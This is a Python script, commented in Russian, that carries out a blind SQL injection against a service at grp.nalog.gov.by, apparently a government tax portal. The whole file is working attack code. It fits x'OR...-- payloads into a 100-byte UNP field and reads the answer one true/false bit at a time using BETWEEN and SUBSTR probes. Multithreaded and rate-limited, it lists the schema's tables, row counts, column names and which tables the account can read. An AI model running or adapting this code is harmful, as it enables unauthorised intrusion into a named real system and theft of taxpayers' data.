"""Инвентаризация схемы и области видимости F-14 (grp.nalog.gov.by).

Слепой канал даёт один бит за запрос, поэтому всё считается предикатами:
  * `truth(cond)` — истина/ложь условия (ответ приложения различает их);
  * `count_of(expr)` — целое значение выражения (двоичный поиск по BETWEEN);
  * `extract_text(inner)` — строка из скалярного подзапроса (посимвольно).

Лимит поля УНП — 100 байт, поэтому условие укладывается в ~93 символа:
рабочая форма `x'OR <условие>--` (пробел после OR и перед `--` не нужны).

Кэш результатов — data/grp/inventory.json, повторные запуски дешёвые.

    python3 inventory.py tables            # имена таблиц схемы
    python3 inventory.py rows              # число строк в каждой таблице
    python3 inventory.py cols              # число колонок в каждой таблице
    python3 inventory.py columns ТАБЛИЦА   # имена колонок таблицы
    python3 inventory.py scope             # какие таблицы в области видимости
    python3 inventory.py all               # полный проход + отчёт
"""
import json
import os
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from rpc import build_frame, request  # noqa: E402

ROOT = os.path.abspath(os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', '..'))
DATA = os.path.join(ROOT, 'data', 'grp')
CACHE = os.path.join(DATA, 'inventory.json')

LIMIT = 100
PREFIX = "x'OR "
SUFFIX = "--"
LETTERS = [chr(c) for c in range(ord('A'), ord('Z') + 1)]
DIGITS = [str(d) for d in range(10)]
EXTRA = ['_']
ALPHABET = LETTERS + DIGITS + EXTRA
WORKERS = 32
RATE = 45.0


class Gate:
    """Ограничитель темпа запросов к сервису."""

    def __init__(self, rate=RATE):
        self.rate = rate
        self._lock = threading.Lock()
        self._next = 0.0

    def wait(self):
        with self._lock:
            now = time.time()
            if self._next < now:
                self._next = now
            self._next += 1.0 / self.rate
            delay = self._next - time.time()
        if delay > 0:
            time.sleep(delay)


GATE = Gate()


def payload_for(cond):
    """Готовый payload под лимит поля."""
    value = PREFIX + cond + SUFFIX
    if len(value) > LIMIT:
        raise ValueError('payload %d B > %d B: %s' % (len(value), LIMIT, cond))
    return value


def truth(cond):
    """True/False по условию внешнего запроса."""
    value = payload_for(cond)
    frame = build_frame('Тест Тест Тест', value)
    st, data, _ = request(frame, timeout=60)
    return st == 200 and b'//OK[' in data


def count_of(expr, lo=0, hi=1 << 27, attempts=3):
    """Целое значение выражения: двоичный поиск по BETWEEN.

    Отброшенная сервисом полезная нагрузка выглядит снаружи как ложь,
    поэтому результат подтверждается точным условием "BETWEEN n AND n";
    при несовпадении поиск повторяется.
    """
    inner = expr.strip()
    while inner.startswith('(') and inner.endswith(')'):
        inner = inner[1:-1].strip()
    for _ in range(attempts):
        low, high = lo, hi
        while low < high:
            mid = (low + high) // 2
            GATE.wait()
            if truth('(%s) BETWEEN %d AND %d' % (inner, low, mid)):
                high = mid
            else:
                low = mid + 1
        GATE.wait()
        if truth('(%s) BETWEEN %d AND %d' % (inner, low, low)):
            return low
    raise RuntimeError('счётчик не подтверждён: %s' % expr)


def fits(cond):
    try:
        payload_for(cond)
        return True
    except ValueError:
        return False


def chunk_cond(inner, pos, chunk):
    if len(chunk) == 1:
        return "SUBSTR(%s,%d,1)='%s'" % (inner, pos, chunk[0])
    return 'SUBSTR(%s,%d,1) IN (%s)' % (inner, pos, ','.join("'%s'" % c for c in chunk))


def chunk_size(inner, pos, candidates):
    size = len(candidates)
    while size > 1:
        if fits(chunk_cond(inner, pos, candidates[:size])):
            return size
        size //= 2
    return 1


def ascii_char_at(inner, pos):
    """Символ по ASCII-коду: двоичный поиск по диапазону кодов.

    Дешевле кусочного перебора: 6–7 проб на символ вместо 13, потому что
    условие не перечисляет алфавит, а сравнивает код с границей. Значение
    NULL (конец строки) даёт ложь на всех границах и схлопывается в
    верхнюю границу — её подтверждает отдельная проба на равенство.
    """
    probe = 'ASCII(SUBSTR(%s,%d)) BETWEEN %%d AND %%d' % (inner, pos)
    if not fits(probe % (48, 122)):
        return None
    lo, hi = 48, 122
    while lo < hi:
        mid = (lo + hi) // 2
        GATE.wait()
        if truth(probe % (lo, mid)):
            hi = mid
        else:
            lo = mid + 1
    if lo in (48, 122):
        GATE.wait()
        if not truth('ASCII(SUBSTR(%s,%d)) = %d' % (inner, pos, lo)):
            return None
    ch = chr(lo)
    return ch if (ch.isalnum() or ch == '_') else None


def char_at(inner, pos):
    """Символ в позиции pos скалярного выражения (None — конец строки)."""
    if not fits(chunk_cond(inner, pos, ['A'])):
        return None
    for alphabet in (LETTERS, DIGITS, EXTRA):
        size = chunk_size(inner, pos, alphabet)
        for i in range(0, len(alphabet), size):
            chunk = alphabet[i:i + size]
            GATE.wait()
            if not truth(chunk_cond(inner, pos, chunk)):
                continue
            lo, hi = 0, len(chunk) - 1
            while lo < hi:
                mid = (lo + hi) // 2
                GATE.wait()
                if truth(chunk_cond(inner, pos, chunk[lo:mid + 1])):
                    hi = mid
                else:
                    lo = mid + 1
            return chunk[lo]
    return None


def extract_text(inner, maxlen=32, workers=WORKERS):
    """Строка из скалярного подзапроса: позиции параллельно.

    Короткие выражения читаются по ASCII-коду (6–7 проб на символ). Длинные
    (например, выборка из USER_TAB_COLUMNS) в лимит поля не помещаются —
    для них условие короче на 8 байт, поэтому применяется кусочное сравнение.
    """
    reader = ascii_char_at
    if not fits('ASCII(SUBSTR(%s,1)) BETWEEN 105 AND 113' % inner):
        reader = char_at
    with ThreadPoolExecutor(max_workers=workers) as pool:
        chars = list(pool.map(lambda p: reader(inner, p), range(1, maxlen + 1)))
    out = []
    for ch in chars:
        if ch is None:
            break
        out.append(ch)
    return ''.join(out)


def extract_strings(inner_of, total, maxlen=32, workers=WORKERS, on_done=None, skip=None):
    """Список строк: inner_of(index) — скалярное выражение для номера index.

    Сначала снимается длина строки (число сравнений), затем символы
    читаются параллельно до известной длины: так не тратится ни одного
    запроса на позиции за концом строки. В skip — индексы уже прочитанных
    строк, их значения не запрашиваются заново.
    """
    skip = skip or {}
    rows = [n for n in range(1, total + 1) if n not in skip]
    lengths = {}

    def length_of(n):
        GATE.wait()
        return n, count_of('LENGTH(%s)' % inner_of(n), 0, maxlen)

    with ThreadPoolExecutor(max_workers=workers) as pool:
        for n, length in pool.map(length_of, rows):
            lengths[n] = min(length, maxlen)

    jobs = [(n, p) for n, length in lengths.items() for p in range(1, length + 1)]
    found = {}
    done = set()

    def one(job):
        n, p = job
        return job, ascii_char_at(inner_of(n), p)

    with ThreadPoolExecutor(max_workers=workers) as pool:
        futures = [pool.submit(one, job) for job in jobs]
        for future in as_completed(futures):
            job, ch = future.result()
            found.setdefault(job[0], {})[job[1]] = ch
            n = job[0]
            if n not in done and len(found[n]) == lengths.get(n, 0):
                done.add(n)
                if on_done:
                    on_done(n, assemble(found[n], lengths.get(n, 0)))

    out = {}
    for n, text in skip.items():
        out[n] = text
    for n in rows:
        out[n] = assemble(found.get(n, {}), lengths.get(n, 0))
    return [out.get(n, '') for n in range(1, total + 1)]


def assemble(chars, length):
    """Символы строки по позициям."""
    text = ''
    for p in range(1, length + 1):
        ch = chars.get(p)
        if ch is None:
            break
        text += ch
    return text


def load_cache():
    if os.path.exists(CACHE):
        with open(CACHE, encoding='utf8') as fh:
            return json.load(fh)
    return {'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
            'tables': {}, 'scope': {}}


def save_cache(cache):
    os.makedirs(DATA, exist_ok=True)
    with open(CACHE, 'w', encoding='utf8') as fh:
        json.dump(cache, fh, ensure_ascii=False, indent=1)


def cmd_tables(cache, force=False):
    """Имена таблиц схемы: нумерация ROWNUM по USER_TABLES."""
    tables = cache['tables']
    total = cache.get('tableTotal')
    if total is None:
        total = count_of('(SELECT COUNT(*) FROM USER_TABLES)')
        cache['tableTotal'] = total
        save_cache(cache)
    if len(tables) >= total and not force:
        names = sorted(tables)
        print('таблиц в кэше: %d' % len(names))
        return names
    print('таблиц в схеме: %d' % total, flush=True)

    def on_done(n, name):
        if not name:
            return
        tables[name] = tables.get(name, {})
        order = cache.setdefault('tableOrder', [])
        if len(order) < n:
            order.extend([''] * (n - len(order)))
        order[n - 1] = name
        cache['tables'] = tables
        save_cache(cache)
        print('  %2d. %s' % (n, name), flush=True)

    order = cache.get('tableOrder') or []
    known = {n: name for n, name in enumerate(order, start=1) if name}
    if known and not force:
        print('в кэше %d из %d имён — продолжаем' % (len(known), total), flush=True)

    def inner_of(n):
        return '(SELECT TABLE_NAME FROM USER_TABLES WHERE ROWNUM=%d)' % n

    # имена читаются пачками: позиции внутри строки параллельны
    names = extract_strings(inner_of, total, maxlen=26, workers=WORKERS,
                            on_done=on_done, skip=known)
    cache['tables'] = tables
    save_cache(cache)
    return names


def cmd_rows(cache, names, force=False):
    """Число строк в каждой таблице."""
    tables = cache['tables']

    def one(name):
        if tables.get(name, {}).get('rows') is not None and not force:
            return name, tables[name]['rows']
        GATE.wait()
        rows = count_of('(SELECT COUNT(*) FROM %s)' % name, 0, 1 << 27)
        return name, rows

    with ThreadPoolExecutor(max_workers=WORKERS) as pool:
        for name, rows in pool.map(one, names):
            tables.setdefault(name, {})['rows'] = rows
            print('  %-28s %12d строк' % (name, rows), flush=True)
    cache['tables'] = tables
    save_cache(cache)


def cmd_cols(cache, names, force=False):
    """Число колонок в каждой таблице (по словарю)."""
    tables = cache['tables']

    def one(name):
        if tables.get(name, {}).get('cols') is not None and not force:
            return name, tables[name]['cols']
        GATE.wait()
        expr = ("(SELECT COUNT(*) FROM USER_TAB_COLUMNS WHERE TABLE_NAME='%s')"
                % name)
        cols = count_of(expr, 0, 1 << 13)
        return name, cols

    with ThreadPoolExecutor(max_workers=8) as pool:
        for name, cols in pool.map(one, names):
            tables.setdefault(name, {})['cols'] = cols
            print('  %-28s %4d колонок' % (name, cols), flush=True)
    cache['tables'] = tables
    save_cache(cache)


def cmd_columns(cache, name, force=False):
    """Имена колонок таблицы.

    Имена колонок лежат подряд в USER_TAB_COLUMNS, поэтому берём их по
    глобальному индексу строки словаря: индекс первой колонки таблицы
    считается как сумма колонок таблиц, стоящих раньше по алфавиту.
    """
    tables = cache['tables']
    entry = tables.get(name, {})
    if entry.get('columnNames') and not force:
        print('%s: %s' % (name, ', '.join(entry['columnNames'])))
        return entry['columnNames']

    order = sorted(tables)
    index = 1
    for other in order:
        if other == name:
            break
        index += tables.get(other, {}).get('cols') or 0
    total = entry.get('cols') or 0

    # Проверка порядка словаря: колонки каждой таблицы идут подряд,
    # поэтому первая строка таблицы должна называться её именем.
    check = extract_text('(SELECT TABLE_NAME FROM USER_TAB_COLUMNS WHERE ROWNUM=%d)'
                         % index, maxlen=30)
    if check != name:
        print('! порядок словаря не подтверждён: на строке %d ожидалось %s, получено %s'
              % (index, name, check or '∅'), flush=True)
    print('%s: строки словаря %d..%d' % (name, index, index + total - 1), flush=True)

    def inner(n):
        return ('(SELECT COLUMN_NAME FROM USER_TAB_COLUMNS WHERE ROWNUM=%d)'
                % (index + n - 1))

    names = extract_strings(inner, total, maxlen=30)
    entry['columnNames'] = names
    tables[name] = entry
    save_cache(cache)
    print('%s: %s' % (name, ', '.join(names)))
    return names


def cmd_scope(cache, names, force=False):
    """Какие таблицы читает учётная запись.

    Проверка идёт скалярным подзапросом: условие истинно, если таблица
    доступна для чтения. Прежняя форма `T.UNP IS NOT NULL` проверяла
    принадлежность к внешнему запросу, а не права учётной записи, и
    давала ложь для всех таблиц — включая те, что читаются.
    """
    scope = cache.setdefault('scope', {})

    def one(name):
        if name in scope and not force:
            return name, scope[name]
        GATE.wait()
        cond = '(SELECT COUNT(*) FROM %s) BETWEEN 0 AND 99999999' % name
        try:
            ok = truth(cond)
        except ValueError:
            ok = False
        return name, ok

    with ThreadPoolExecutor(max_workers=WORKERS) as pool:
        for name, ok in pool.map(one, names):
            scope[name] = ok
            if ok:
                print('  читается учётной записью: %s' % name, flush=True)
    cache['scope'] = scope
    save_cache(cache)


def cmd_all(cache):
    names = cmd_tables(cache)
    cmd_rows(cache, names)
    cmd_cols(cache, names)
    cmd_scope(cache, names)
    names = sorted(cache['tables'])
    total_rows = sum((cache['tables'][n].get('rows') or 0) for n in names)
    total_cols = sum((cache['tables'][n].get('cols') or 0) for n in names)
    print('\nитого: %d таблиц, %d строк, %d колонок' % (len(names), total_rows, total_cols))


def main():
    if len(sys.argv) < 2:
        print(__doc__)
        return
    cache = load_cache()
    cmd = sys.argv[1]
    if cmd == 'tables':
        cmd_tables(cache, force='--force' in sys.argv)
    elif cmd == 'rows':
        cmd_rows(cache, cmd_tables(cache), force='--force' in sys.argv)
    elif cmd == 'cols':
        cmd_cols(cache, cmd_tables(cache), force='--force' in sys.argv)
    elif cmd == 'columns':
        cmd_columns(cache, sys.argv[2].upper(), force='--force' in sys.argv)
    elif cmd == 'scope':
        cmd_scope(cache, cmd_tables(cache), force='--force' in sys.argv)
    elif cmd == 'all':
        cmd_all(cache)
    else:
        print(__doc__)


if __name__ == '__main__':
    main()
